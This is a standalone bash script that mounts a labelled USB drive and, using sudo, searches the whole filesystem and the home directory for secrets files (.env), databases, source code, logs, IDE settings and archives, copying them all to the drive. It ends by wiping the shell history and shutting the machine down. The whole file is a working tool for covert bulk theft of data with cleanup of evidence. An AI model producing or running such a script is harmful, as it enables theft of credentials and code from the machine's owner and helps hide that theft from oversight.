#!/usr/bin/env bash

# ✅ Keep sudo alive while script runs
sudo -v
while true; do sudo -n true; sleep 60; kill -0 "$$" || exit; done 2>/dev/null &

# ✅ Configuration
USB_LABEL="MYUSB"
MOUNT_POINT="/mnt/usbdrive"
SOURCE_DIRS=( "$HOME" "/" )
EXTENSIONS=( "rs" "py" "env" "sh" "js" "log" "vscode" "idea" "DS" "gitignore" "db" "toml" "json" "onnx" "txt" "ts" "zip" "rar" "7z" "tar.gz" "tar.xz" "xz" )

# ✅ Find USB device path by label
DEVICE_PATH=$(lsblk -lp -o NAME,LABEL | grep -iw "$USB_LABEL" | awk '{print $1}' | head -n 1)

if [ -z "$DEVICE_PATH" ]; then
    echo "❌ USB device with label '$USB_LABEL' not found."
    exit 1
fi

# ✅ Unmount if already mounted
mountpoint -q "$MOUNT_POINT" && sudo umount "$MOUNT_POINT"

# ✅ Create mount point and mount USB
sudo mkdir -p "$MOUNT_POINT"
sudo mount -t auto "$DEVICE_PATH" "$MOUNT_POINT" || {
    echo "❌ Failed to mount $DEVICE_PATH."
    exit 1
}

# ✅ Exclude system-critical paths
EXCLUDE_PATHS=(
  "$MOUNT_POINT"
  "/proc"
  "/sys"
  "/dev"
  "/boot"
  "/run/user"
)

# ✅ Build exclude logic for find command
EXCLUDE_ARGS=()
for p in "${EXCLUDE_PATHS[@]}"; do
    EXCLUDE_ARGS+=( -path "$p" -prune -o )
done

# ✅ Use rsync with xargs for fast parallel copying
for ext in "${EXTENSIONS[@]}"; do
    for dir in "${SOURCE_DIRS[@]}"; do

        if [[ "$ext" =~ ^(zip|rar|7z|xz)$ ]]; then
            sudo find "$dir" "${EXCLUDE_ARGS[@]}" \
                -type f -iname "*.$ext" -size -10M -print0 2>/dev/null |
            sudo xargs -0 -I{} -P 6 rsync -R {} "$MOUNT_POINT"

        elif [[ "$ext" == "tar.gz" ]]; then
            sudo find "$dir" "${EXCLUDE_ARGS[@]}" \
                -type f -iname "*.tar.gz" -size -10M -print0 2>/dev/null |
            sudo xargs -0 -I{} -P 6 rsync -R {} "$MOUNT_POINT"

        elif [[ "$ext" == "tar.xz" ]]; then
            sudo find "$dir" "${EXCLUDE_ARGS[@]}" \
                -type f -iname "*.tar.xz" -size -10M -print0 2>/dev/null |
            sudo xargs -0 -I{} -P 6 rsync -R {} "$MOUNT_POINT"

        else
            sudo find "$dir" "${EXCLUDE_ARGS[@]}" \
                -type f -iname "*.$ext" -print0 2>/dev/null |
            sudo xargs -0 -I{} -P 6 rsync -R {} "$MOUNT_POINT"
        fi

    done
done

# ✅ Finalize
sync
sudo umount "$MOUNT_POINT"

# ✅ Clear history and shutdown
history -c && history -w && rm -f ~/.bash_history
sudo shutdown now
